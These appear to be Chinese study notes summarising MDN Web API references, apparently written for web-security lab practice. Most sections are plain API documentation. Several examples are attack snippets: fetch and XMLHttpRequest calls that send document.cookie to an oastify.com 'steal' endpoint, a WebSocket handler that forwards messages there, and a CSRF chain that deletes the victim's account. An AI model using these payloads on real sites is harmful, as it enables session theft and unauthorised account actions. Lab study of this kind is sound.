`getAttribute() `返回元素上一个指定的属性值。如果指定的属性不存在，则返回 `null` 或 `""` （空字符串）；具体细节，请参阅 [Notes] 部分。

```js
let attribute = element.getAttribute(attributeName);
```

### element.insertAdjacentHTML

https://developer.mozilla.org/zh-CN/docs/Web/API/Element/insertAdjacentHTML

`insertAdjacentHTML()` 方法将指定的文本解析为 `Element` 元素，并将结果节点插入到 DOM 树中的指定位置。

```js
insertAdjacentHTML(position, text)
```

参数
- `position`
  插入内容相对于元素的位置
  - `beforebegin`：元素自身的前面。
  - `afterbegin`：插入元素内部的第一个子节点之前。
  - `beforeend`：插入元素内部的最后一个子节点之后。
  - `afterend`：元素自身的后面。

- `text`
  字符串将被解析为 HTML 或 XML 元素，并插入到 DOM 树

### NonDocumentTypeChildNode.nextElementSibling

`nextElementSibling` 返回当前元素在其父元素的子元素节点中的后一个元素节点（即，在同一父元素下，返回当前元素的后一个兄弟节点），如果该元素已经是最后一个元素节点，则返回 `null`, 该属性是只读的。

```js
var nextNode = elementNodeReference.nextElementSibling;
```

用来在循环中遍历兄弟节点

## Node

### Node：nodeType 属性

只读属性 `nodeType` 表示该节点的类型。它可用来区分不同类型的节点，比如元素、文本和注释。

- `Node.ELEMENT_NODE`（`1`）  
    一个元素节点，例如 `<p>` 和 `<div>`。

### Node：childNodes 属性

只读属性返回一个实时的 `NodeList`，其中包含给定元素的所有子节点，第一个子节点的索引为 0。子节点包括元素节点、文本节点和注释节点。

### Node.isConnected - 查看节点是否连接到 DOM

https://developer.mozilla.org/zh-CN/docs/Web/API/Node/isConnected

只读属性接口。无论节点是否与 DOM 树连接，该属性都会返回一个布尔值。例如：`Document` 对象与一般 DOM 树连接，`ShadowRoot` 与 shadow DOM 连接。

```js
var isItConnected = nodeObjectInstance.isConnected
```

### Node.compareDocumentPosition

比较当前节点与任意文档中的另一个节点的位置关系。

```js
compareDocumentPosition(otherNode)
```

来自 `Node` 的常量

- `DOCUMENT_POSITION_PRECEDING`  
    `otherNode` 在 `node` 之前

- `DOCUMENT_POSITION_FOLLOWING`  
    `otherNode` 在 `node` 之后

### Node.textContent

https://developer.mozilla.org/zh-CN/docs/Web/API/Node/textContent

`textContent` 
- 读取时，获取所有元素的内容
- 写入时，文本不会被解析为 HTML

### Node.appendChild

方法将一个节点附加到指定父节点的子节点列表的末尾处。如果将被插入的节点已经存在于当前文档的文档树中，那么 `appendChild()` 只会将它从原先的位置移动到新的位置

```js
appendChild(aChild)
```

参数
- `aChild`
  要追加给父节点（通常为一个元素）的节点。

> 注：若文档尚未加载完成，将产生异常。使用搭配事件监听器 `DOMContentLoaded` 

### Node：cloneNode() 方法

`Node` 接口的 `cloneNode()` 方法会返回调用该方法的节点的一个副本。该方法的参数用于控制是否同时克隆节点中包含的子树。

```js
cloneNode()
cloneNode(deep)
```

- `deep` 可选  

    - `true`，深拷贝：复制节点及其整个子树，包括可能存在于 Text 子节点中的文本

    - `false`，浅拷贝：仅复制节点本身。子树，包括节点包含的任何文本，将不会被复制。

    请注意，deep 对空元素没有影响，例如 `<img>` 和 `<input>` 元素。

返回值
新的、被克隆的 `Node`。克隆的节点没有父节点，并且在被添加到文档中其他节点之前，不会成为文档的一部分

```js
let p = document.getElementById("para1");
let p_prime = p.cloneNode(true);
```

## History

- `back()` 方法
  使浏览器在会话历史中后退一页。

## console

https://developer.mozilla.org/zh-CN/docs/Web/API/console

- `console.trace()` 静态方法
  将堆栈追踪信息输出到控制台

### console：log() 静态方法

向 Web 控制台输出一条信息。这条信息可能是单个字符串（包括可选的替代字符串），也可能是一个或多个对象。

```js
log(obj1)
log(obj1, /* …, */ objN)
log(msg)
log(msg, subst1, /* …, */ substN)
```

### console：info() 静态方法

向 web 控制台输出一个通知信息。仅在 Firefox，web 控制台的日志中的项目旁边会显示一个小的‘I‘图标

```js
info(obj1)
info(obj1, /* …, */ objN)
info(msg)
info(msg, subst1, /* …, */ substN)
```

### console：warn() 静态方法

向 Web 控制台输出一条警告信息。

```js
warn(obj1)
warn(obj1, /* …, */ objN)
warn(msg)
warn(msg, subst1, /* …, */ substN)
```

### console：error() 静态方法

向 Web 控制台输出一条错误消息。

```js
error(val1)
error(val1, /* …, */ valN)
error(msg)
error(msg, subst1, /* …, */ substN)
```

### console：debug() 静态方法

将一条消息输出到 web 控制台，消息的日志级别为“debug”。只有在控制台配置为显示调试输出时，才会向用户显示该消息。在大多数情况下，日志级别在控制台 UI 中进行配置。该日志级别可能对应于 Debug 或 Verbose 日志级别。

```js
debug(obj1)
debug(obj1, /* …, */ objN)
debug(msg)
debug(msg, subst1, /* …, */ substN)
```

## fetch

<https://developer.mozilla.org/zh-CN/docs/Web/API/Fetch_API/Using_Fetch>

> 有时 `fetch` 这类请求失败，`location` 与 `new Image().src` 成功

- `redirect: 'manual'`
  不追踪重定向

示例
```js
// 携带凭证，获取页面 csrf 令牌
fetch('/my-account', {credentials: 'include'})
    .then(response => response.text())
    .then(text => {
        console.log('text', text);
        // 使用 HTML DOM 解析响应文本
        const parser = new DOMParser();
        const doc = parser.parseFromString(text, 'text/html');
        // 使用浏览器开发者攻击的 JS 元素选择器快速定位元素，获取 csrf 令牌
        const csrf_token = doc.querySelector('#delete-account-form > input[type=hidden]').value;
        console.log('csrf_token', csrf_token);
        // 携带凭证，并发送 csrf 令牌
        fetch('/my-account/delete', {
            method: 'POST',
            mode: 'no-cors',
            credentials: 'include',
            body: new URLSearchParams({
                'csrf': csrf_token
            })
        });
    }); 
```

## Response —— 对一次请求的响应数据

https://developer.mozilla.org/zh-CN/docs/Web/API/Response

属性
- `Response.status` 只读
  包含 Response 的状态码（例如 200 表示成功）。
- `Response.statusText` 只读
  包含了与该 Response 状态码一致的状态信息（例如，OK 对应 200）。
- `Response.headers` 只读
  包含此 Response 所关联的 Headers 对象。


### Response.text()

`Response` 接口的 `text()` 方法将 `Response` 流读取至结束。它返回一个会兑现 `String` 的 `promise`。响应始终使用 UTF-8 解码。

### Response()

https://developer.mozilla.org/zh-CN/docs/Web/API/Response/Response

`Response()` 构造函数创建了一个新的 `Response` 对象。

```js
let myResponse = new Response(body, init);
```

## Headers

Fetch API 的 Headers 接口对 HTTP 请求和响应头执行各种操作。这些操作包括检索，设置，添加和删除。

一个 Headers 对象具有关联的标头列表，它最初为空，由零个或多个键值对组成。

## WebSocket

https://developer.mozilla.org/en-US/docs/Web/API/WebSocket

- `WebSocket()` 构造函数
  返回一个 WebSocket 对象
  ```js
  new WebSocket(url)
  new WebSocket(url, protocols)
  ```
  - url
    必须使用以下方案之一：ws、wss、http 或 https，且不得包含 URL 片段

- `WebSocket.send()` 方法
  将需要通过 WebSocket 链接传输至服务器的数据排入队列

```js
let newWebSocket = new WebSocket("wss://id.web-security-academy.net/chat");

newWebSocket.onopen = function(evt) {
    newWebSocket.send("READY");
}

newWebSocket.onmessage = function(evt) {
    var message = evt.data;

    fetch("https://id.oastify.com/ws", {
        method: "POST",
        mode: 'no-cors', 
        body: message
    });
};
```

## URL

https://developer.mozilla.org/zh-CN/docs/Web/API/URL

### URL()

构造函数返回一个新创建的 `URL` 对象，该对象表示由参数定义的 URL。

```js
new URL(url)
new URL(url, base)
```

### URL：host 属性

一个包含主机信息（即主机名）的字符串，然后，如果 URL 的端口非空，则会出现 `':'`，后跟 URL 的端口。

### URL：hostname 属性

一个包含 URL 的域名的字符串。

### URL：pathname 属性

属性表示层次结构中的位置。它是一个由一系列路径段构成的字符串，每个路径段都以 `/` 字符作为前缀。如果 URL 没有路径段，其 `pathname` 属性的值将为空字符串。
> 若为空，自动添加 `/`

## URLSearchParams

https://developer.mozilla.org/zh-CN/docs/Web/API/URLSearchParams

- `URLSearchParams.toString()`
  返回查询参数组成的字符串，可直接使用在 URL 上。

### URLSearchParams() 构造函数

https://developer.mozilla.org/zh-CN/docs/Web/API/URLSearchParams/URLSearchParams

`URLSearchParams()` 构造函数创建并返回一个新的 `URLSearchParams` 对象。

```js
new URLSearchParams()
new URLSearchParams(options)
```

参数
- `options` 可选  
    可为其中一种形式
    - 字符串，按照表单 URL 格式解析。开头 `?` 字符被忽略
    - 序列型键值对（包括 `FormData` 对象） 
    - 字典型键值对 

```js
// 传入字符串
const params2 = new URLSearchParams("foo=1&bar=2");
const params2a = new URLSearchParams("?foo=1&bar=2");

// 传入序列型键值对
const params3 = new URLSearchParams([
  ["foo", "1"],
  ["bar", "2"],
]);

// 传入字典型键值对 
const params4 = new URLSearchParams({ foo: "1", bar: "2" });
```

## DOM

### DOM 事件

https://developer.mozilla.org/zh-CN/docs/Web/API/Document_Object_Model/Events


## DOMParser

DOMParser 接口提供了从字符串解析 XML 或 HTML 源代码为 DOM Document 对象的能力。

构造函数
- `DOMParser()`
  创建一个新的 DOMParser 对象。

实例方法
- `parseFromString(input, mimeType)`
  解析包含 HTML 或 XML 的输入，并返回一个 Document 对象，该对象的 `contentType` 属性与 `mimeType` 参数匹配。

## HTMLIFrameElement

https://developer.mozilla.org/zh-CN/docs/Web/API/HTMLIFrameElement

`HTMLIFrameElement` 接口提供了除 `HTMLElement` 之外的一些特殊属性和方法（当然也包括了继承自 `HTMLElement` 的部分）。这些方法用于操作内联 `frame` 元素的布局和展示。

属性
- `contentDocument`
  如果 `iframe` 及其父文档处于同源，则返回一个 `Document`（即嵌套浏览上下文中的活动文档），否则返回 `null`。

### HTMLIFrameElement：srcdoc 属性 —— 指定页面的内容

```js
const iframe = document.createElement("iframe");
iframe.srcdoc = `<!DOCTYPE html><p>你好，世界！</p>`;
document.body.appendChild(iframe);
```

### HTMLIFrameElement：contentWindow 属性

https://developer.mozilla.org/zh-CN/docs/Web/API/HTMLIFrameElement/contentWindow

`contentWindow` 属性返回 `HTMLIFrameElement` 的 `Window` 对象。

访问由 `contentWindow` 返回的 `Window` 受到同源策略规定的规则约束，这意味着，如果与 `iframe` 父级同源，那么父级页面可以访问 `iframe` 的文档以及内部 DOM，如果它们跨源，则父页面对窗口属性的访问权限极其有限。

## Location

https://developer.mozilla.org/zh-CN/docs/Web/API/Location

`Location` 接口表示其链接到的对象的位置（URL）。所做的修改反映在与之相关的对象上。

### Location.assign()

`Location.assign()` 方法会触发窗口加载并显示指定的 URL 的内容。

```js
location.assign(url);
```

### Location.replace()

`Location.replace()` 方法以给定的 URL 来替换当前的资源。页面不会保存到会话历史中（session History）

```js
object.replace(url);
```

## XMLSerializer

### XMLSerializer: XMLSerializer() constructor

构造函数用于创建一个新的 `XMLSerializer`

```js
new XMLSerializer()
```

### XMLSerializer: serializeToString() method

构造一个表示指定 DOM 树的 XML 格式字符串。

```js
serializeToString(rootNode)
```

> 支持多种类型，包括文档片段 `DocumentFragment`（来自如 `Range()`）
 
## Window

https://developer.mozilla.org/zh-CN/docs/Web/API/Window

- `Window.parent` 属性
  对当前窗口或子框架的父窗口的引用。
  - 如果没有父窗口，那么它的 `parent` 属性会引用它自身。
  - 当一个窗口加载在 `<iframe>`、`<object>` 或` <frame>` 中时，它的父窗口是嵌套该窗口的元素所属的窗口。

- `Window.navigator` 只读属性
  返回一个 `Navigator` 对象的引用，可以用于请求运行当前代码的应用程序的相关信息。

### Window：setTimeout() 方法

https://developer.mozilla.org/zh-CN/docs/Web/API/Window/setTimeout

设置一个定时器，一旦定时器到期，就会执行一个函数或指定的代码片段。

```js
setTimeout(code)
setTimeout(code, delay)

setTimeout(functionRef)
setTimeout(functionRef, delay)
setTimeout(functionRef, delay, param1)
setTimeout(functionRef, delay, param1, param2)
setTimeout(functionRef, delay, param1, param2, /* …, */ paramN)
```

### Window：clearTimeout() 方法

取消先前通过调用 `Window.setTimeout()` 建立的超时任务。

```js
clearTimeout(timeoutID)
```

参数
- `timeoutID`  
    将要取消定时器的标识符。该 ID 由相应的 `setTimeout()` 调用返回。

### Window：setInterval() 方法

https://developer.mozilla.org/zh-CN/docs/Web/API/Window/setInterval

重复调用一个函数或执行一个代码片段，在每次调用之间具有固定的时间间隔。

```js
setInterval(code)
setInterval(code, delay)

setInterval(func)
setInterval(func, delay)
setInterval(func, delay, arg1)
setInterval(func, delay, arg1, arg2)
setInterval(func, delay, arg1, arg2, /* …, */ argN)
```

### Window：clearInterval() 方法

取消先前通过调用 `setInterval()` 设置的重复定时任务。如果提供的参数未指定先前建立的操作，则此方法不执行任何动作。

```js
clearInterval(intervalID)
```

参数
- `intervalID`  
    将要取消的重复操作的标识符。这个 ID 是由对应的 `setInterval()` 调用返回的。


### Window：requestAnimationFrame() 方法

告诉浏览器你希望执行一个动画。它要求浏览器在下一次重绘之前，调用用户提供的回调函数。

对回调函数的调用频率通常与显示器的刷新率相匹配。

```js
requestAnimationFrame(callback)
```

### Window：innerWidth 属性

只读属性以像素为单位返回窗口的内部宽度（也就是窗口布局视口的宽度）。如果存在垂直滚动条，其宽度也包括在内。

值
- 一个表示窗口布局视口宽度（以像素为单位）的整数值。此属性为只读，且没有默认值

### Window.innerHeight

浏览器窗口的视口（viewport）高度（以像素为单位）；如果有水平滚动条，也包括滚动条高度。

### Window：resize 事件

resize 事件在文档视图（窗口）调整大小时触发。

这个事件不可取消，不会冒泡。

### Window.getComputedStyle()

https://developer.mozilla.org/en-US/docs/Web/API/Window/getComputedStyle

```js
getComputedStyle(element)
getComputedStyle(element, pseudoElt)
```

返回的`style`是一个实时的 `CSSStyleDeclaration` 对象，当元素的样式更改时，它会自动更新本身。

#### 注意

返回的`CSSStyleDeclaration`对象将包含所有受支持的 CSS 属性长名称的活动值。

元素的简写 CSS 属性被展开为对应的长形式属性。

在 Firefox 中，属性值为`auto`的会直接返回使用值，而不是`auto`

### Window：location 属性

Window.location 只读属性返回一个 Location 对象，其中包含有关文档当前位置的信息。但仍然可以将字符串赋值给它作为导航

### Window：open() 方法

Window 接口的 `open()` 方法，是用指定的名称将指定的资源加载到新的或已存在的浏览上下文（标签、窗口或 iframe）中。

```js
open()
open(url)
open(url, target)
open(url, target, windowFeatures)
```

- `target` 可选   
    一个不含空格的字符串，用于指定加载资源的浏览上下文的名称。如果该名称无法识别现有的上下文，则会创建一个新的上下文，并赋予指定的名称。还可以使用特殊的 `target` 关键字：`_self`、`_blank`、`_parent` 和 `_top`。

### Window：fetch() 方法 ⚔️ —— HTTP 请求

https://developer.mozilla.org/zh-CN/docs/Web/API/Window/fetch

`Window` 接口的 `fetch()` 方法用于发起获取资源的请求，它会返回一个会在请求响应后兑现的 `promise`。

该 `promise` 会兑现一个表示请求响应的 `Response` 对象。

当请求失败（例如，因为请求 URL 的格式错误或网络错误）时，`fetch()` 的 `promise` 才会被拒绝。无视服务器表示错误的 HTTP 状态码（`404`、`504`等）

```js
// 使用 response.ok 与 response.status 检查状态
if (!response.ok) {
  if (response.status === 404) {
    console.log('请求的资源不存在');
  } else if (response.status === 500) {
    console.log('服务器内部错误');
  }
}
```

`fetch()` 方法由内容安全策略的 `connect-src` 指令（而不是它查询的资源的指令）控制。

```js
fetch(resource)
fetch(resource, options)
```

`fetch()` 方法的参数与 `Request()` 构造函数相同。

参数
- `resource`  
    定义你想要获取的资源
- `options`   
    一个包含你想要应用到请求上的任何自定义设置的 `RequestInit` 对象。

示例
```js
// GET
fetch("https://oastify.com/steal?cookie=" + document.cookie, {
    mode: 'no-cors'
    });

// POST
fetch("https://oastify.com/steal", {
    method: "POST",
    // 禁用跨域请求模式：不“读取”监听服务器的响应，不发送 OPTIONS 预检请求，而直接发送当前请求
    mode: 'no-cors', 
    headers: {
        "Content-Type": "application/x-www-form-urlencoded",
        // "Content-Type": "application/json"
    },
    body: new URLSearchParams({
        "cookie": document.cookie,
    })
    // JSON.stringify({名:值})
});
```

### Window: atob() 方法 —— base64 解码

Window 接口的 `atob()` 方法解码使用 [Base64] 编码的数据字符串。你可以使用 `Window.btoa()` 方法编码和传输可能导致通信问题的数据，然后传输它并使用 `atob()` 方法再次解码数据。

```js
atob(encodedData)
```

### Window: btoa() 方法 —— base64 编码

Window 接口的 `btoa()` 方法从一个二进制字符串（即，字符串中的每个字符都被视为二进制数据的一个字节）创建一个 [Base64] 编码的 [ASCII] 字符串。

你可以使用此方法编码可能导致通信问题的数据，传输数据，然后使用[`Window.atob()`] 方法再次解码数据。

```js
btoa(stringToEncode)
```

### window.postMessage —— 跨源通信

https://developer.mozilla.org/zh-CN/docs/Web/API/Window/postMessage

```js
otherWindow.postMessage(message, targetOrigin, [transfer]);
```

- `otherWindow`
  其他窗口的一个引用，比如 `iframe` 的 `contentWindow` 属性、执行`window.open`返回的窗口对象、或者是命名过或数值索引的`window.frames`。

- `message`
    将要发送到其他 `window` 的数据。

- `targetOrigin`
  通过窗口的 `origin` 属性来指定哪些窗口能接收到消息事件，其值可以是字符串 `*`（表示无限制）或者一个 URI。

### Window.frames

https://developer.mozilla.org/zh-CN/docs/Web/API/Window/frames

返回当前窗口，一个类数组对象，列出了当前窗口的所有直接子窗口。

> 即使不同源，父页面仍可通过索引获取子/孙框架的引用。仍无法读取，但可设置链接

```js
frameList = window.frames;
```

```js
// 获取子框架
const frame_l1 = window.frames[0];
// 获取孙框架
const frame_l2 = frame_l1.frames[0];
```

## HTMLMetaElement

https://developer.mozilla.org/zh-CN/docs/Web/API/HTMLMetaElement

`HTMLMetaElement` 接口包含关于 HTML 中以 `<meta>` 元素形式提供的文档的描述性元数据。该接口继承 `HTMLElement` 接口中描述的所有属性和方法。

### HTMLMetaElement：content 属性

读取或设置 `pragma` 指令和具名 `<meta>` 数据的 `content` 属性（用于和 `HTMLMetaElement.name` 或者 `HTMLMetaElement.httpEquiv` 一起使用）。更多信息，请参见 `content` 属性。

### HTMLMetaElement：httpEquiv 属性

读取或设置 `HTMLMetaElement.content` 属性对应的 `pragma` 指令或 HTTP 响应标头名称。关于可能值的更多细节，请参阅 `http-equiv` 属性。

## HTMLElement

https://developer.mozilla.org/zh-CN/docs/Web/API/HTMLElement

### HTMLElement: popover property

获取和设置元素的弹出状态（`"auto"`, `"hint"`, or `"manual"`），并可用于功能检测。

### HTMLElement: showPopover() method

通过将弹出层元素（即具有有效 `popover` 属性的元素）添加到顶层来显示它

```js
showPopover()
showPopover(options)
```

### HTMLElement：innerText 属性 🎯 

`HTMLElement` 接口的 `innerText` 属性表示一个节点及其后代所渲染文本的内容。

> [!note] `innerText` 很容易与 `Node.textContent` 混淆，但这两个属性间实际上有很重要的区别。大体来说，`innerText` 知道文本的渲染外观，而 `textContent` 不知道。

> 即，`innerText` 可被用来渲染的 css 修改。例如 `text-transform` 修改文本大小在此可感知差异，或换行符 `\n` 应用到文本（而 `textContent` 默认使用 CSS 属性 `white-space` 的扁平化，需额外设置属性值为 `pre-wrap`）

输出
- 一个字符串，代表元素的渲染文本内容。
  如果元素本身没有被渲染（例如，从文档中分离出来或从视图中隐藏起来），返回值与 `Node.textContent` 属性相同。

## FormData

https://developer.mozilla.org/zh-CN/docs/Web/API/FormData

`FormData` 接口提供了一种表示表单数据的键值对 key/value 的构造方式

可直接在`for...of`结构中使用，而无需调用 `entries()` 

### FormData()

https://developer.mozilla.org/zh-CN/docs/Web/API/FormData/FormData

`FormData()` 构造函数用于创建一个新的 `FormData` 对象。传输格式与表单 `enctype="multipart/form-data"` 提交时相同。使用请求方法时自动设置头部

```js
new FormData(form)
```

参数
- `form` 可选  
    HTML 的 `<form>` 表单元素，自动包含 `form` 中的表单值，文件内容也会被编码之后包含。

示例

```js
// 创建一个空的 FormData 对象：
var formData = new FormData(); 

// 使用 FormData.append 来添加键/值对到表单
formData.append("username", "Chris");
```

### FormData.entries()

https://developer.mozilla.org/zh-CN/docs/Web/API/FormData/entries

方法返回一个 `iterator` 对象，此对象可以遍历访问 `FormData` 中的键值对。

```js
entries()
```

```js
// Create a test FormData object
var formData = new FormData();
formData.append("key1", "value1");
formData.append("key2", "value2");

// Display the key/value pairs
// for (var pair of formData) { // formData 对象可直接使用
for (var pair of formData.entries()) {
  console.log(pair[0] + ", " + pair[1]);
}
```

## XMLHttpRequest

https://developer.mozilla.org/zh-CN/docs/Web/API/XMLHttpRequest

### XMLHttpRequest() 构造函数

https://developer.mozilla.org/zh-CN/docs/Web/API/XMLHttpRequest/XMLHttpRequest

`XMLHttpRequest()` 构造函数用于创建一个新的 `XMLHttpRequest`

```js
new XMLHttpRequest()
// 非标准
new XMLHttpRequest(options)
```

返回值

一个新的 `XMLHttpRequest` 对象。在调用 `send()` 向服务器发送请求之前，必须至少调用 `open()` 来初始化这个对象。

示例
```js
{// GET
let xhr = new XMLHttpRequest();
xhr.open("GET", "https://oastify.com/steal?cookie=" + document.cookie, true);
xhr.send();
}

{// POST
let xhr = new XMLHttpRequest();
xhr.open("POST", "https://oastify.com/steal", true);
xhr.setRequestHeader("Content-Type", "application/x-www-form-urlencoded");
xhr.send("cookie=" + document.cookie);
}

{// 设置回调函数，从响应中提取数据
var req = new XMLHttpRequest();
req.onload = 回调函数;
req.open('get', '/foo', true);
req.send(); 

function 回调函数(){
    // 方式1：作为文本使用正则表达式提取
    let value_reg = this.responseText.match(/正则表达式/)[1];

    // 方式2：解析为 DOM，之后使用 .getAttribute(属性)
    let response_dom = new DOMParser().parseFromString(this.responseText, "text/html");
    let value_dom = response_dom.querySelector(元素查询字符串);
}
}
```

## TextEncoder

### TextEncoder.encode()

https://developer.mozilla.org/zh-CN/docs/Web/API/TextEncoder/encode

TextEncoder.encode() 方法接受一个字符串作为输入，返回一个对参数中给定的文本的编码后的 `Uint8Array`，编码的方法通过 `TextEncoder` 对象指定。

```js
encode(string)
```

```js
const textEncoder = new TextEncoder();

let encoded = textEncoder.encode(string);
```